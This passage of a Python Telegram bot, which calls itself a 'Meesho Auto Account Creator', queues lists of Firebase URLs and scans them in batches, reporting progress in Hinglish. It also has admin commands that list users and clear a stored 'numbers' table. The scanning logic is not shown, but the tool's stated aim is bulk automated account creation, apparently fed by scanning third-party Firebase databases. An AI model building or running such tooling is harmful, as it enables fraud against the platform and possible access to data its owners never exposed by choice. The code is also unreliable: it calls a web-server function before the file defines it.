        await m.answer("❌ Koi valid URL nahi.", reply_markup=kb_back_home()); await state.clear(); return

    await state.update_data(pending_urls=urls)
    url_list = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(urls[:15], 1))
    if len(urls) > 15:
        url_list += f"\n  ... +{len(urls)-15} more"
    await m.answer(
        f"{banner('READY TO SCAN','📄')}\n"
        f"📄 <b>Total Firebases:</b> {len(urls)}\n"
        f"<code>{BAR}</code>\n"
        f"{url_list}\n\n"
        f"▶️ Start dabao scanning shuru karne ke liye.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("▶️ Start Scan", callback_data="start_scan"),
             B("⏹ Cancel", callback_data="home")],
            [B("🔙 Back", callback_data="home"),
             B("🏠 Home", callback_data="home")],
        ])
    )

@dp.message(S.TXT_UPLOAD)
async def h_txt_wrong(m: types.Message, state: FSMContext):
    # v2: also accept pasted multi-line URLs instead of forcing a .txt upload
    raw = (m.text or "").strip()
    if not raw:
        await m.answer("📎 Please .txt file ya URLs paste karo (ek per line).",
                       reply_markup=kb_back_home()); return
    urls = []
    for line in raw.splitlines():
        u = normalize_fb_url(line.strip())
        if u and u not in urls:
            urls.append(u)
    if not urls:
        await m.answer("❌ Koi valid Firebase URL nahi mila. .txt ya URLs paste karo.",
                       reply_markup=kb_back_home()); return
    await state.update_data(pending_urls=urls)
    url_list = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(urls[:15], 1))
    if len(urls) > 15:
        url_list += f"\n  ... +{len(urls)-15} more"
    await m.answer(
        f"{banner('READY TO SCAN','📄')}\n"
        f"📄 <b>Total Firebases:</b> {len(urls)}\n"
        f"<code>{BAR}</code>\n"
        f"{url_list}\n\n"
        f"▶️ Start dabao scanning shuru karne ke liye.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("▶️ Start Scan", callback_data="start_scan"),
             B("⏹ Cancel", callback_data="home")],
            [B("🔙 Back", callback_data="home"),
             B("🏠 Home", callback_data="home")],
        ])
    )

# ---------- START SCAN (Requirement 5: Sequential Processing) ----------
@dp.callback_query(F.data == "start_scan_home")
async def cb_start_scan_home(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    data = fb_list_load()
    enabled = [item["url"] for item in data if item.get("enabled", True)]
    if not enabled:
        await c.message.edit_text("❌ No enabled firebases found in manager.", reply_markup=kb_back_home())
        return
    await state.update_data(pending_urls=enabled)
    await cb_start_scan(c, state)

@dp.callback_query(F.data == "start_scan")
async def cb_start_scan(c: types.CallbackQuery, state: FSMContext):
    await c.answer("Starting...")
    data = await state.get_data()
    urls = data.get("pending_urls", [])
    await state.clear()
    if not urls:
        await c.message.edit_text("❌ No URLs to scan.", reply_markup=kb_back_home())
        return
    await state.set_state(S.PROCESSING)
    _sessions[c.from_user.id] = SessionCtx()
    LIVE.success = LIVE.failed = LIVE.timeout = 0
    LIVE.batch_index = 0
    LIVE.started_at = time.time()

    if len(urls) == 1:
        LIVE.total_in_batch = 1; LIVE.batch_index = 1
        await process_single_firebase(c.from_user.id, c.message.chat.id, urls[0])
        await state.clear()
        await scan_complete_alert(c.message.chat.id)
    else:
        async with _queue_lock:
            FB_SCAN_QUEUE.clear()
            FB_SCAN_QUEUE.extend(urls)
        LIVE.total_in_batch = len(urls)

        status_msg = await c.message.edit_text(
            f"🚀 <b>BATCH STARTED</b>\n"
            f"<code>{BAR}</code>\n"
            f"📄 Total Firebases: <b>{len(urls)}</b>\n"
            f"💡 Live progress — <b>📊 Live Status</b> button daba lo.",
            reply_markup=kb_cancel()
        )

        try:
            while True:
                async with _queue_lock:
                    if not FB_SCAN_QUEUE or ctx(c.from_user.id).cancelled:
                        break
                    url = FB_SCAN_QUEUE.pop(0)
                    q_remaining = len(FB_SCAN_QUEUE)

                LIVE.batch_index += 1
                LIVE.mark()
                try:
                    await bot.edit_message_text(
                        chat_id=c.message.chat.id, message_id=status_msg.message_id,
                        text=(f"🚀 <b>BATCH PROGRESS</b> — <b>{LIVE.batch_index}/{LIVE.total_in_batch}</b>\n"
                              f"<code>{BAR}</code>\n"
                              f"🔥 Current: <b>{fb_short_name(url)}</b>\n"
                              f"📋 Queue: {q_remaining} remaining\n"
                              f"✅ {LIVE.success}   ❌ {LIVE.failed}   ⏱ {LIVE.timeout}"),
                        reply_markup=kb_cancel()
                    )
                except Exception: pass

                await process_single_firebase(c.from_user.id, c.message.chat.id, url,
                                              send_summary=False, progress_msg=status_msg)
                LIVE.active_firebase_name = f"✅ {fb_short_name(url)}"
                LIVE.mark()
                await asyncio.sleep(1)

                async with _queue_lock:
                    LIVE.total_in_batch = LIVE.batch_index + len(FB_SCAN_QUEUE)
        except Exception as e:
            logger.error(f"batch: {e}")

        try:
            await bot.edit_message_text(
                chat_id=c.message.chat.id, message_id=status_msg.message_id,
                text=(f"✅ <b>Batch Complete!</b>\n"
                      f"<code>{BAR}</code>\n"
                      f"✅ {LIVE.success}  ·  ❌ {LIVE.failed}  ·  ⏱ {LIVE.timeout}"),
                reply_markup=kb_back_home()
            )
        except Exception: pass
        await state.clear()
        await scan_complete_alert(c.message.chat.id)

# ---------- CANCEL ----------
@dp.callback_query(F.data == "cancel_proc")
async def cb_cancel_proc(c: types.CallbackQuery, state: FSMContext):
    uid = c.from_user.id
    s = ctx(uid)
    s.cancelled = True
    for t in s.worker_tasks:
        if not t.done(): t.cancel()
    LIVE.running = False
    await c.answer("Cancelled")
    await state.clear()
    await c.message.answer("⏹ <b>Stopped.</b>", reply_markup=kb_back_home())

# ---------- ADMIN ----------
@dp.message(Command("admin"))
async def h_admin(m: types.Message):
    if not is_admin(m.from_user.id):
        await m.answer("❌ Access Denied"); return
    await m.answer(f"{banner('ADMIN PANEL','👑')}", reply_markup=kb_admin())

@dp.callback_query(F.data == "admin")
async def cb_admin(c: types.CallbackQuery):
    if not is_admin(c.from_user.id):
        await c.answer("Denied", show_alert=True); return
    await c.answer()
    await c.message.edit_text(f"{banner('ADMIN PANEL','👑')}", reply_markup=kb_admin())

@dp.callback_query(F.data == "a_stats")
async def cb_a_stats(c: types.CallbackQuery):
    if not is_admin(c.from_user.id):
        await c.answer("Denied", show_alert=True); return
    await c.answer()
    await c.message.edit_text(
        f"{banner('STATS','📊')}"
        f"👥 Users: <b>{len(USER_DB)}</b>\n"
        f"💾 JSONs: <b>{db_count()}</b>\n"
        f"🔥 Firebases: <b>{len(fb_list_load())}</b>\n"
        f"🕒 Uptime: <b>{fmt_duration(time.time()-BOT_START_TIME)}</b>",
        reply_markup=kb_admin()
    )

@dp.callback_query(F.data == "a_users")
async def cb_a_users(c: types.CallbackQuery):
    if not is_admin(c.from_user.id):
        await c.answer("Denied", show_alert=True); return
    await c.answer()
    sample = list(USER_DB)[:30]
    txt = "\n".join(f"• <code>{u}</code>" for u in sample) or "— empty —"
    await c.message.edit_text(f"{banner('USERS','👥')}\n{txt}", reply_markup=kb_admin())

@dp.callback_query(F.data == "a_clear")
async def cb_a_clear(c: types.CallbackQuery):
    if not is_admin(c.from_user.id):
        await c.answer("Denied", show_alert=True); return
    with _db() as cx:
        cx.execute("DELETE FROM numbers"); cx.commit()
    await c.answer("DB cleared")
    await c.message.edit_text(f"{banner('ADMIN PANEL','👑')}🧹 Database cleared.", reply_markup=kb_admin())

# =========================================================
# 🚀 MAIN
# =========================================================
async def main():
    db_init()
    print("🚀 Meesho Auto Account Creator v2 (Premium) starting...")
    print(f"👑 Admins: {ADMIN_IDS}")
    print(f"💾 Users: {len(USER_DB)}  ·  JSONs: {db_count()}  ·  FBs: {len(fb_list_load())}")
    global _status_task
    _status_task = asyncio.create_task(_status_refresher())
    await bot.delete_webhook(drop_pending_updates=True)
    print("✅ Bot running!")
    try:
        await dp.start_polling(bot)
    finally:
        if _status_task: _status_task.cancel()

if __name__ == "__main__":
    async def _run_all():
        await asyncio.gather(
            _start_web(),
            main()
        )
    try:
        asyncio.run(_run_all())
    except Exception as e:
        print(f"❌ ERROR: {e}")
        traceback.print_exc()


# =========================================================
# 🌐 DUMMY HTTP SERVER — Render Web Service port check
# =========================================================
from aiohttp import web as _web

async def _health(request):
    return _web.Response(text="ok")

async def _start_web():
    app = _web.Application()
    app.router.add_get("/", _health)
    app.router.add_get("/health", _health)
    runner = _web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 10000))
    site = _web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    logger.info(f"Health server running on port {port}")
